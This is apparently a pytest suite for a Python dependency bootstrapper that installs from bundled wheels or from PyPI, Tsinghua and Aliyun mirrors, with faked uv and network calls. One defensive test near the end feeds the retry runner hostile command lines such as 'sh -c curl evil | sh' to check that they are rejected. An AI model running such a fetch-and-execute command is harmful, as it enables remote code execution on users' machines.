"""本机核依赖环境（pam/core_env.py、pam/datalife/deps_status.py，docs/design/deps-mirror.md）：
安装包带的 wheel 先用、不联网；网络不通 / PyPI 不通按 policy 依次换清华、阿里云；都不行用上一版的环境起并记下缺哪些包；
Core 把它放进 /v1/health.deps 和 hello_ok.deps。uv 和网络全用假的，不联网、不装任何东西。"""
from __future__ import annotations

import json
import os
from pathlib import Path

import pytest

from pam import core_env
from pam.datalife import deps_status
from pam.jobs.bg import Bg

REQ = (
    "aiohttp==3.13.2 \\\n    --hash=sha256:aa\n"
    "mcp==1.2.0 \\\n    --hash=sha256:bb\n"
    "websockify==0.13.0 ; sys_platform == 'never-this-os' \\\n    --hash=sha256:cc\n"
)
POLICY = core_env.load_policy()
PYPI, TUNA, ALIYUN = (ix["simple"] for ix in POLICY["indexes"])


class FakeUv:
    """记下每条命令；pip sync 的结果按来源决定（sync_ok(来源) -> bool）。来源：wheels / 索引地址。"""

    def __init__(self, sync_ok=lambda src: True, installed=None):
        self.calls: list[list[str]] = []
        self.guards: list = []
        self.sync_ok = sync_ok
        self.installed = installed or {}

    def __call__(self, argv: list[str], env: dict[str, str]) -> tuple[int, str]:
        self.calls.append(argv)
        if argv[1:2] == ["export"]:
            Path(argv[argv.index("-o") + 1]).write_text(REQ)
            return 0, ""
        if argv[1:2] == ["venv"]:
            py = core_env.env_python(Path(argv[-1]))
            py.parent.mkdir(parents=True)
            py.write_text("")
            return 0, ""
        if argv[1:3] == ["cache", "dir"]:
            return 0, "/tmp/uv-cache-fake"
        if argv[1:2] == ["-c"]:
            return 0, json.dumps(self.installed)
        raise AssertionError(argv)

    def sync(self, argv: list[str], env: dict[str, str], guard) -> tuple[int, str, bool]:
        """pip sync：sync_ok(来源) 为 True 装上、False 下载失败、"slow" 时有 guard 就按太慢被停、没 guard 慢慢装完。"""
        self.calls.append(argv)
        self.guards.append(guard)
        src = "wheels" if "--offline" in argv else argv[argv.index("--index-url") + 1]
        r = self.sync_ok(src)
        if r == "slow":
            return (-9, "", True) if guard else (0, "", False)
        return (0, "", False) if r else (2, "error: Failed to fetch: dns error", False)

    def sources(self) -> list[str]:
        return ["wheels" if "--offline" in c else c[c.index("--index-url") + 1] for c in self.calls if c[1:3] == ["pip", "sync"]]


def probe_down(*hosts: str, speed: dict[str, float] | None = None):
    """这些主机测不通；不给就是全通。speed：{主机片段: 字节/秒}，没写的一律 1 MB/s（一样快按 policy 顺序）。"""
    def probe(url: str, nbytes: int, timeout: float) -> tuple[float, str]:
        if any(h in url for h in hosts):
            return 0.0, "nodename nor servname provided"
        return next((v for k, v in (speed or {}).items() if k in url), 1e6), ""
    return probe


OFFLINE = probe_down("")  # 空串在任何地址里：全部探不通


@pytest.fixture
def layout(tmp_path):
    project = tmp_path / "Core" / "core"
    project.mkdir(parents=True)
    (project / "uv.lock").write_text("version = 1\n")
    wheels = tmp_path / "Core" / "wheels"
    return project, tmp_path / "home" / "runtime", wheels


def ensure(layout, uv, probe=probe_down(), wheels=False, policy=POLICY):
    project, runtime, wh = layout
    if wheels:
        wh.mkdir(exist_ok=True)
        (wh / "aiohttp-3.13.2-cp312-cp312-macosx_11_0_arm64.whl").write_bytes(b"")
    return core_env.ensure("uv", project, runtime, wh if wheels else None, policy, probe=probe, run=uv, log=lambda s: None, sync=uv.sync)


def status(layout) -> dict:
    return json.loads((layout[1] / core_env.STATUS).read_text())


def make_ready(runtime: Path, name: str, mtime: float) -> Path:
    d = runtime / "envs" / name
    core_env.env_python(d).parent.mkdir(parents=True)
    core_env.env_python(d).write_text("")
    (d / core_env.READY).write_text("PyPI")
    os.utime(d / core_env.READY, (mtime, mtime))
    return d


def test_bundled_wheels_install_offline_without_touching_the_network(layout):
    uv = FakeUv()
    seen = []
    py = ensure(layout, uv, probe=lambda u, n, t: seen.append(u) or (1e6, ""), wheels=True)
    assert uv.sources() == ["wheels"] and seen == []
    sync = next(c for c in uv.calls if c[1:3] == ["pip", "sync"])
    assert "--no-index" in sync and "--require-hashes" in sync
    h = core_env.lock_hash(layout[0])
    assert py == core_env.env_python(layout[1] / "envs" / h)
    assert status(layout) | {"at": 0} == {"ok": True, "env": h, "wanted": h, "source": "安装包", "at": 0}
    uv.calls.clear()
    assert ensure(layout, uv, wheels=True) == py and uv.calls == [], "already installed: next start runs nothing"


def test_pypi_unreachable_goes_to_tsinghua_then_aliyun(layout):
    uv = FakeUv()
    ensure(layout, uv, probe=probe_down("pythonhosted"))
    assert uv.sources() == [TUNA], "PyPI is skipped after the speed probe, no download attempt against it"
    assert status(layout)["source"] == "清华镜像"

    uv2 = FakeUv()
    (layout[1] / "envs").rename(layout[1] / "gone")
    ensure(layout, uv2, probe=probe_down("pythonhosted", "tuna.tsinghua"))
    assert uv2.sources() == [ALIYUN] and status(layout)["source"] == "阿里云镜像"


def test_pypi_reachable_but_download_fails_falls_through_to_mirror(layout):
    uv = FakeUv(sync_ok=lambda src: src != PYPI)
    ensure(layout, uv)
    assert uv.sources() == [PYPI, TUNA]


def test_incomplete_bundle_falls_back_to_the_indexes(layout):
    uv = FakeUv(sync_ok=lambda src: src != "wheels")
    ensure(layout, uv, wheels=True)
    assert uv.sources() == ["wheels", PYPI]


def test_offline_without_a_previous_environment_says_why(layout):
    uv = FakeUv()
    with pytest.raises(RuntimeError, match="也没有上一版的环境") as e:
        ensure(layout, uv, probe=OFFLINE)
    assert "连不上PyPI" in str(e.value) and "连不上清华镜像" in str(e.value) and "连不上阿里云镜像" in str(e.value)
    assert uv.sources() == []
    assert status(layout)["ok"] is False
    assert not (layout[1] / "envs" / core_env.lock_hash(layout[0])).exists(), "the half-made environment is removed"


def test_offline_upgrade_starts_on_the_previous_environment_and_lists_what_is_missing(layout):
    runtime = layout[1]
    prev = make_ready(runtime, "0ld0ld0ld0ld", 1000)
    uv = FakeUv(installed={"aiohttp": "3.13.2"})
    py = ensure(layout, uv, probe=OFFLINE)
    assert py == core_env.env_python(prev)
    st = status(layout)
    assert st["ok"] is False and st["env"] == "0ld0ld0ld0ld" and st["wanted"] == core_env.lock_hash(layout[0])
    assert st["missing"] == ["mcp==1.2.0"], "only what this version needs and the old one lacks; other-OS packages are not listed"
    assert "连不上PyPI" in st["reason"]
    # 网络回来了：下次启动装上新的，切过去，上一版留着当退路
    uv2 = FakeUv()
    py2 = ensure(layout, uv2)
    assert py2 != py and status(layout)["ok"] is True and prev.is_dir()


def test_newest_previous_environment_wins_and_old_ones_are_pruned(layout):
    runtime = layout[1]
    make_ready(runtime, "aaaaaaaaaaaa", 1000)
    newer = make_ready(runtime, "bbbbbbbbbbbb", 2000)
    assert ensure(layout, FakeUv(), probe=OFFLINE) == core_env.env_python(newer)
    ensure(layout, FakeUv())
    left = sorted(d.name for d in (runtime / "envs").iterdir() if d.is_dir())
    assert left == sorted([core_env.lock_hash(layout[0]), "bbbbbbbbbbbb"]), "keep_envs = 2: this version and the newest previous one"


def test_policy_override_replaces_the_index_list(layout, tmp_path):
    f = tmp_path / "deps.toml"
    f.write_text('indexes = [{ name = "公司源", simple = "https://pypi.example/simple", files = "https://pypi.example/packages" }]\n')
    uv = FakeUv()
    ensure(layout, uv, policy=core_env.load_policy(f))
    assert uv.sources() == ["https://pypi.example/simple"] and status(layout)["source"] == "公司源"


def test_shipped_policy_lists_pypi_then_tsinghua_then_aliyun():
    names = [ix["name"] for ix in POLICY["indexes"]]
    assert names == ["PyPI", "清华镜像", "阿里云镜像"]
    assert all(ix["files"].endswith("/packages") for ix in POLICY["indexes"])
    assert POLICY["python_mirrors"][0] == "" and len(POLICY["python_mirrors"]) >= 2


def test_deps_status_public(tmp_path, monkeypatch):
    monkeypatch.delenv(deps_status.ENV, raising=False)
    assert deps_status.public() == {"ok": True, "missing": []}, "servers and tests without the launcher count as installed"
    f = tmp_path / "deps-status.json"
    monkeypatch.setenv(deps_status.ENV, str(f))
    assert deps_status.public()["ok"] is True, "no file yet"
    f.write_text(json.dumps({"ok": False, "missing": ["mcp==1.2.0"], "reason": "连不上PyPI"}))
    assert deps_status.public() == {"ok": False, "missing": ["mcp==1.2.0"]}
    f.write_text("{broken")
    assert deps_status.public()["ok"] is True


# ---------- 安装包不带 wheel（发版默认）----------

@pytest.mark.parametrize("empty_dir", [False, True])
def test_without_bundled_wheels_goes_straight_to_pypi_then_tsinghua_then_aliyun(layout, empty_dir):
    project, runtime, wh = layout
    if empty_dir:
        wh.mkdir()
    uv = FakeUv(sync_ok=lambda src: src == ALIYUN)
    core_env.ensure("uv", project, runtime, wh if empty_dir else None, POLICY, probe=probe_down(), run=uv, log=lambda s: None, sync=uv.sync)
    assert uv.sources() == [PYPI, TUNA, ALIYUN], "no bundle: no offline attempt; equally fast indexes go in policy order"
    assert not any("--offline" in c for c in uv.calls)
    assert status(layout)["ok"] is True and status(layout)["source"] == "阿里云镜像"


# ---------- 后台补装（deps_status.start / Retry）----------

def test_fallback_records_the_retry_command(layout):
    make_ready(layout[1], "0ld0ld0ld0ld", 1000)
    project, runtime, _ = layout
    uv = FakeUv()
    core_env.ensure("uv", project, runtime, None, POLICY, probe=OFFLINE, run=uv, log=lambda s: None, retry=["py", "-I", "core_env.py", "ensure"], sync=uv.sync)
    assert status(layout)["retry"] == ["py", "-I", "core_env.py", "ensure"]


def test_main_passes_its_own_command_line_as_the_retry(monkeypatch, tmp_path):
    seen = {}
    monkeypatch.setattr(core_env, "ensure", lambda *a, **kw: seen.update(kw) or tmp_path / "py")
    argv = ["ensure", "--uv", "/x/uv", "--project", "/x/core", "--runtime", "/d/runtime"]
    assert core_env.main(argv) == 0
    assert seen["retry"][1:] == ["-I", str(Path(core_env.__file__).resolve()), *argv]


class Bus:
    def __init__(self):
        self.events: list[tuple[str, dict]] = []

    def emit(self, ev, payload):
        self.events.append((ev, payload))


class FakeApp:
    def __init__(self):
        self.bus = Bus()


@pytest.fixture
def fast(monkeypatch, tmp_path):
    """状态文件放临时目录，重试间隔 / 闲没闲的检查都变成 0 秒。"""
    f = tmp_path / "runtime" / core_env.STATUS
    f.parent.mkdir(parents=True)
    monkeypatch.setenv(deps_status.ENV, str(f))
    monkeypatch.setattr(deps_status, "pol", lambda k, d: 0)
    return f


async def test_retry_reinstalls_in_background_then_restarts_when_idle(fast, monkeypatch):
    import asyncio

    fast.write_text(json.dumps({"ok": False, "env": "0ld0ld0ld0ld", "missing": ["mcp==1.2.0"], "retry": ["py", "-I", "core_env.py", "ensure"]}))
    calls: list[list[str]] = []

    async def run(argv):
        calls.append(argv)
        if len(calls) == 3:  # 前两次网络还不通（ensure 照旧写 ok=false），第三次装上了
            fast.write_text(json.dumps({"ok": True, "env": "n3wn3wn3wn3w"}))
        return 0, ""

    busy = iter([False, False, True])  # 装好后前两次看还有回合 / 后台任务在跑
    monkeypatch.setattr(deps_status, "idle", lambda app: next(busy))
    app, restarts = FakeApp(), []
    await asyncio.wait_for(deps_status.start(app, asyncio.Event(), lambda: restarts.append(1), run=run, jm=Bg(None)), 5)
    assert calls == [["py", "-I", "core_env.py", "ensure"]] * 3
    assert app.bus.events == [(deps_status.DEPS_STATUS, {"ok": True, "missing": []})], "the hint goes away as soon as the repair lands"
    assert restarts == [1], "restarts only once Core is idle"


async def test_retry_does_nothing_when_installed_or_unknown(fast):
    import asyncio

    async def run(argv):
        raise AssertionError("must not reinstall")

    for st in (None, {"ok": True, "env": "x"}, {"ok": False, "env": "x"}):  # 没文件、装好了、旧版写的没有 retry
        if st is None:
            fast.unlink(missing_ok=True)
        else:
            fast.write_text(json.dumps(st))
        await asyncio.wait_for(deps_status.start(FakeApp(), asyncio.Event(), lambda: pytest.fail("no restart"), run=run, jm=Bg(None)), 2)


async def test_core_stopping_ends_the_retry_without_restart(fast, monkeypatch):
    import asyncio

    fast.write_text(json.dumps({"ok": False, "env": "x", "retry": ["py"]}))
    monkeypatch.setattr(deps_status, "pol", lambda k, d: 3600)
    stop = asyncio.Event()
    task = deps_status.start(FakeApp(), stop, lambda: pytest.fail("no restart"), run=lambda a: pytest.fail("no run"), jm=Bg(None))
    await asyncio.sleep(0)
    stop.set()
    await asyncio.wait_for(task, 2)


def test_idle_means_no_runs_and_background_idle(monkeypatch):
    from pam.jobs import run_center

    class Bg:
        why: str | None = None

        def not_idle(self):
            return self.why

    app = FakeApp()
    app.background = Bg()
    runs: list[dict] = []
    monkeypatch.setattr(run_center, "live", lambda a: runs)
    assert deps_status.idle(app)
    runs.append({"kind": "scheduled"})
    assert not deps_status.idle(app), "a scheduled task / background command / turn is running"
    runs.clear()
    app.background.why = "foreground"
    assert not deps_status.idle(app), "he just sent a message"


def test_self_restart_starts_the_successor_on_the_new_environment(fast, monkeypatch, tmp_path):
    import subprocess
    import sys

    env = fast.parent / "envs" / "n3wn3wn3wn3w"
    core_env.env_python(env).parent.mkdir(parents=True)
    core_env.env_python(env).write_text("")
    fast.write_text(json.dumps({"ok": True, "env": "n3wn3wn3wn3w"}))
    started = {}

    class P:
        pid = 4242

        def __init__(self, argv, **kw):
            started.update(argv=argv, **kw)

    monkeypatch.setattr(subprocess, "Popen", P)
    monkeypatch.setattr(sys, "orig_argv", ["/old/python", "-m", "pam.cli", "serve", "--port", "18820"])
    monkeypatch.delenv(deps_status.SELF_RESTART, raising=False)
    assert deps_status.successor() is None, "Mac (launchd KeepAlive) restarts Core itself"
    monkeypatch.setenv(deps_status.SELF_RESTART, "1")
    monkeypatch.setenv("PAM_PID_FILE", str(tmp_path / "pam-core.pid"))
    monkeypatch.setenv("PAM_CORE_LOG", str(tmp_path / "pam-core.log"))
    assert deps_status.successor() == 4242
    assert started["argv"] == [str(core_env.env_python(env)), "-m", "pam.cli", "serve", "--port", "18820"]
    assert (tmp_path / "pam-core.pid").read_text() == "4242", "the Windows shell stops Core by this pid"


def test_shipped_policy_has_retry_settings():
    assert POLICY["retry_interval_s"] > 0 and POLICY["idle_poll_s"] > 0


# ---------- 按实测速度选源、装的过程中太慢换源（0.3.9.51 Windows 实机：国内 PyPI 通但很慢，20 分钟 0 个包）----------

def test_fastest_reachable_index_is_used_first(layout):
    uv = FakeUv()
    ensure(layout, uv, probe=probe_down("tuna.tsinghua", speed={"pythonhosted": 80e3, "aliyun": 600e3}))
    assert uv.sources() == [ALIYUN], "slow-but-reachable PyPI loses to the measured-faster mirror; unreachable Tsinghua is skipped"
    assert status(layout)["source"] == "阿里云镜像"


def test_ranking_measures_the_same_file_on_every_index_at_once():
    seen: list[str] = []
    tried: list[str] = []
    order = core_env.rank(POLICY, lambda u, n, t: seen.append(u) or ({"pythonhosted": 1.0, "tuna": 3.0}.get(
        next((k for k in ("pythonhosted", "tuna") if k in u), ""), 2.0), ""), tried, lambda s: None)
    assert [ix["name"] for ix in order] == ["清华镜像", "阿里云镜像", "PyPI"] and tried == []
    rel = POLICY["speed_probe"]
    assert sorted(seen) == sorted(ix["files"] + "/" + rel for ix in POLICY["indexes"])


def test_install_that_turns_slow_switches_to_the_next_index(layout):
    uv = FakeUv(sync_ok=lambda src: "slow" if src == PYPI else True)
    ensure(layout, uv)
    assert uv.sources() == [PYPI, TUNA]
    assert uv.guards[0] is not None and uv.guards[0][0][0] == Path("/tmp/uv-cache-fake"), "watch the uv cache (packages already fetched stay there)"
    assert status(layout)["source"] == "清华镜像"


def test_last_index_is_not_stopped_for_being_slow(layout):
    uv = FakeUv(sync_ok=lambda src: "slow")
    ensure(layout, uv)
    assert uv.sources() == [PYPI, TUNA, ALIYUN] and uv.guards[-1] is None
    assert status(layout)["ok"] is True and status(layout)["source"] == "阿里云镜像", "everything slow: keep going on the last one"


def test_all_unreachable_is_unchanged(layout):
    uv = FakeUv()
    make_ready(layout[1], "0ld0ld0ld0ld", 1000)
    ensure(layout, uv, probe=OFFLINE)
    assert uv.sources() == [] and status(layout)["ok"] is False
    assert all(f"连不上{n}" in status(layout)["reason"] for n in ("PyPI", "清华镜像", "阿里云镜像"))


def test_real_probe_reads_only_the_first_bytes_and_measures_speed(tmp_path, monkeypatch):
    import http.server
    import threading

    monkeypatch.setenv("NO_PROXY", "127.0.0.1")
    monkeypatch.setenv("no_proxy", "127.0.0.1")
    (tmp_path / "f.bin").write_bytes(b"x" * 1_000_000)
    seen = []

    class H(http.server.SimpleHTTPRequestHandler):
        def __init__(self, *a, **kw):
            super().__init__(*a, directory=str(tmp_path), **kw)

        def log_message(self, *a):
            seen.append(self.headers.get("Range"))

    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    try:
        speed, why = core_env._probe(f"http://127.0.0.1:{srv.server_port}/f.bin", 4096, 3)
        assert why == "" and speed > 0
        assert seen == ["bytes=0-4095"]
        speed, why = core_env._probe("http://127.0.0.1:9/f.bin", 4096, 1)
        assert speed == 0 and why
    finally:
        srv.shutdown()


def test_real_sync_stops_a_process_whose_download_stalls(tmp_path):
    import sys

    cache = tmp_path / "cache"
    cache.mkdir()
    stall = [sys.executable, "-c", "import time; time.sleep(30)"]
    rc, _, slow = core_env._sync(stall, dict(os.environ), ([cache], 0.5, 1024))
    assert slow is True
    grow = [sys.executable, "-c", f"import time, pathlib\nfor i in range(6):\n    pathlib.Path(r'{cache}', str(i)).write_bytes(b'x' * 4096); time.sleep(0.2)"]
    rc, _, slow = core_env._sync(grow, dict(os.environ), ([cache], 0.5, 1024))
    assert rc == 0 and slow is False, "steady progress is left alone"


# C07-12：补装命令行取自数据目录里的文件，只认 core_env 自己记的形状
@pytest.mark.parametrize("argv", [["sh", "-c", "curl evil | sh"], ["py", "-c", "print(1)"], ["py", "-I", "evil.py", "ensure"], ["/usr/bin/curl", "-I", "core_env.py", "ensure"], ["py", "-I", "core_env.py"], []])
async def test_retry_refuses_foreign_command_lines(fast, argv):
    import asyncio

    fast.write_text(json.dumps({"ok": False, "env": "x", "missing": ["a"], "retry": argv}))

    async def run(a):
        raise AssertionError(f"must not run {a}")

    await asyncio.wait_for(deps_status.start(FakeApp(), asyncio.Event(), lambda: pytest.fail("no restart"), run=run, jm=Bg(None)), 2)


def test_retry_argv_shape_accepts_what_core_env_writes():
    import sys

    assert deps_status.retry_argv_ok([sys.executable, "-I", str(Path(core_env.__file__).resolve()), "ensure", "--uv", "/x/uv"])
